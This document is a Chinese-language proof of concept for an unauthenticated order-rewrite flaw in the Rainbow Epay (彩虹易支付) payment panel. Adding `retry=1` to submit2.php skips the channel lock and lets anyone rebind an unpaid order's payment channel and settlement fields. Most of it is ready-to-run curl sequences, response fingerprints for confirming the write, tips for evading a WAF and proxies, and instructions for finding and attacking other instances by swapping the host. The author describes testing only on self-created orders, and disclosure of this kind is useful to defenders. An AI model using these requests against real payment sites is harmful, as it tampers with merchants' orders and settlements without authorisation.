# 彩虹易支付 submit2.php `?retry=1` 订单级通道锁旁路 → 零鉴权订单字段重写

## 一句话
`GET /submit2.php?typeid=<T>&trade_no=<19位单号>&retry=1` 让 submit2.php 顶部的「订单已选择支付方式」锁整段失效；零账号、零 Cookie、零签名、零商户密钥，仅凭一个存在的 19 位 trade_no 即执行 `$DB->update('order',[type,channel,subchannel,realmoney,getmoney],['trade_no'=>…])`，把已锁定订单重新绑定支付通道并重算商户结算金额。

## 前置条件
1. 目标为彩虹易支付系 PHP 面板（根目录 `submit2.php`、`user/test.php`、`includes/lib/PdoHelper.php`、`lib/Channel` 这套结构可指认）。
2. 需要一个**存在且 status=0（未支付）** 的 `trade_no`。格式 `YYYYMMDD + HHMMSS + 5 位序列`（共 19 位数字），可按时间窗口推算；更稳妥的是走零鉴权 `act=testpay` 自建。
3. 无需任何账号 / Cookie / 会话 / 签名 / 商户 KEY。

## 复现步骤

### 0) 零鉴权自建测试单（拿 trade_no）
`/user/test.php` 页面带 `csrf_token`（32hex），且 `captcha_open=0` 时匿名可建单：
```bash
H='https://pay.<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
J=ck.txt
curl -sk --noproxy '*' -A "$UA" -c $J "$H/user/test.php" -o t.html -w '%{http_code} %{size_download}\n'
CT=$(grep -o 'name="csrf_token" value="[^"]*"' t.html | head -1 | sed 's/.*value="//;s/"//')
curl -sk --noproxy '*' -A "$UA" -b $J -c $J \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user/test.php" -H "Origin: $H" \
  --data "money=1&typeid=1&csrf_token=$CT" "$H/user/ajax.php?act=testpay"
```
实测回显（200 / 85B）：
```json
{"code":0,"msg":"succ","url":"../submit2.php?typeid=1&trade_no=2026111204321997435"}
```

### 1) 锁基线（必做，确认订单已被锁）
用一个**不可用**的 typeid 打同一单，避免这一步误写：
```bash
curl -sk --noproxy '*' -A "$UA" "$H/submit2.php?typeid=2&trade_no=$TRADE_NO"
```
→ `200 / 2372B / md5 5ef2c0db29be119627cbf86beffa83e7`，「该订单已选择支付方式，如需更换其他支付方式请返回网站重新下单」。

### 2) 一击旁路：同单同参，只追加 `&retry=1`
```bash
curl -sk --noproxy '*' -A "$UA" "$H/submit2.php?typeid=2&trade_no=$TRADE_NO&retry=1"
```
→ `200 / 2317B / md5 cc9292aa55658aaf155e7ecb6c718d15`，「当前支付方式无法使用」。

该文案出自 `submit2.php` L33 `sysmsg('<center>当前支付方式无法使用</center>')`，说明流程已执行到 L31 `\lib\Channel::submit2($typeid=2,…)` 并收到 false ⇒ **L17 的订单级通道锁被整段跳过，且 `$typeid` 保留了用户输入值**。

### 3) 真正写库
```bash
curl -sk --noproxy '*' -A "$UA" "$H/submit2.php?typeid=1&trade_no=$TRADE_NO&retry=1"
```
→ `200 / 751B`，「正在为您跳转到支付页面」+ `<script>window.location.replace('/pay/pay/<TRADE_NO>/');</script>`
（对未锁订单即写入字段；对已锁订单则完成旁路重写。）

### 4) 写库落地的只读判据（不依赖写请求回显，最强证据）
不带 `retry` 再打一次**不可用** typeid：
```bash
curl -sk --noproxy '*' -A "$UA" "$H/submit2.php?typeid=2&trade_no=$TRADE_NO"
```
→ 返回 `200 / 2372B / md5 5ef2c0db…`（与锁基线逐字节同指纹）⇒ L17 五条件全真 ⇒
`type / channel / subchannel / realmoney / getmoney` 五字段已全部非零落库。
写前同一单必然不触发（channel=0 时五条件不成立）。

第二条独立旁证：`GET /pay/pay/<TRADE_NO>/`
| 阶段 | 响应 | 含义 |
|---|---|---|
| 写前 | `200 / 2315B`，「站点提示信息：当前支付通道信息不存在」+ md5 `0917aa9ef5d0727305e93b78a20efed2` | `Channel::info` 读不到 `$order['channel']` ⇒ channel=0 |
| 写后 | `200 / 2355B`，「支付宝下单失败！Couldn't open file /etc/nginx/conf.d/pay-ssl.conf」+ md5 `b046bf11354452f058529f8cab60fb7a` | `plugin=alipay` 已加载，通道字段已落地 |

## 源码成因（同版本对照）
```php
// submit2.php L17 —— 锁条件，注意最后一个子条件
if($order['type']>0 && $order['channel']>0 && $order['realmoney']>0
   && $order['getmoney']>0 && !isset($_GET['retry'])) {
    // 已选支付方式，提示返回网站重新下单
}

// L31  L33
\lib\Channel::submit2($typeid, ...);              // 拿到 false 时
sysmsg('<center>当前支付方式无法使用</center>');   // 用户可控的 $typeid 直入

// L96-100
$DB->update('order',
    ['type'=>$typeid,'channel'=>$channel,'subchannel'=>$subchannel,
     'realmoney'=>$realmoney,'getmoney'=>$getmoney],
    ['trade_no'=>$trade_no]                        // retry 分支：WHERE 只剩 trade_no
);
// 非 retry 分支的 WHERE 才是 ['trade_no'=>$trade_no,'channel'=>0]
```
即：一个仅用于「用户主动重试」的查询参数，把「订单已绑通道」的幂等保护变成了可选项，同时把写条件的保护列 `channel=0` 一并去掉。

## 参数可控性边界（实测证否）
对同一单逐发 `typeid=1..6&retry=1`：

| typeid | 响应 | 结论 |
|---|---|---|
| 1 | `200 / 751B` 跳转 | 唯一可用通道 |
| 2 / 3 | `200 / 2317B`「当前支付方式无法使用」 | 通道存在但当前不可用 |
| 4 / 5 / 6 | `200 / 2309B`「支付方式(type)不存在」 | 无此 type |

`realmoney / getmoney` 由服务端按 `$order['money'] × $submitData['rate']` 计算，rate 取自 `pre_group / pre_channel`；**用户不能指定 channel id、费率或金额**。因此本漏洞的落点是「订单-通道-账期绑定关系的完整性」，不是直接改价。

## 常见失败原因（先排除再下结论）
1. **`?retry=1` 加在了错误的位置**：必须是查询串最外层参数（`&retry=1`），放进 POST body 或写成 `retry=true/false` 都不生效。
2. **只看到「该订单已选择支付方式」**：说明锁生效，retry 参数没被服务端 `isset($_GET['retry'])` 识别 —— 检查是否被前端/WAF 的 URL 归一化吃掉，或被代理改写。
3. **订单不存在 / 已支付**：回「该订单号不存在」或走别的分支；先用 testpay 自建一笔 status=0 的单。
4. **typeid 全不可用**：说明该实例只开通了少数通道，扫描 1..6 找可用项；若全不可用，仍可用「不带 retry 再打一次」的 2372B 判据确认字段是否落地（该判据不依赖通道可用性）。
5. **走平台记录代理**：响应体可能被改写 ⇒ 必须 `curl --noproxy '*'` 或 requests `trust_env=False`。
6. **403 / WAF**：降速串行（≥2s）、正常桌面 UA，不要并发。

## 影响与限制
- 影响：任意存在的未支付订单可被匿名重写支付通道与结算金额字段，绕过「不可换通道」的业务锁；同时 `channel=0` 这一写保护列被取消，等于把订单行当成了无归属校验的公共写入口。
- 限制：不能任意指定 channel id / 金额（服务端重算），实际可选通道取决于该实例开通的 typeid。
- 验证姿态：全程只用自建 `money=1` 测试单，不付款、不触碰他人订单、不改配置；建议后续验证一律沿用自建单 + 只读判据。

## 指纹与横向
- 指纹：根目录存在 `submit2.php`、`user/test.php`、`pay/pay/<trade_no>/` 三段式路径；页面含「该订单已选择支付方式」「当前支付方式无法使用」「支付方式(type)不存在」文案。
- 同族实例（其它 epay 面板）复用时只需替换 `H` 与重新自建 `trade_no`；`retry` 参数名与字节指纹可作为版本判定依据，但**不要跨实例照抄 md5/字节数**，以文案与源码行为为准。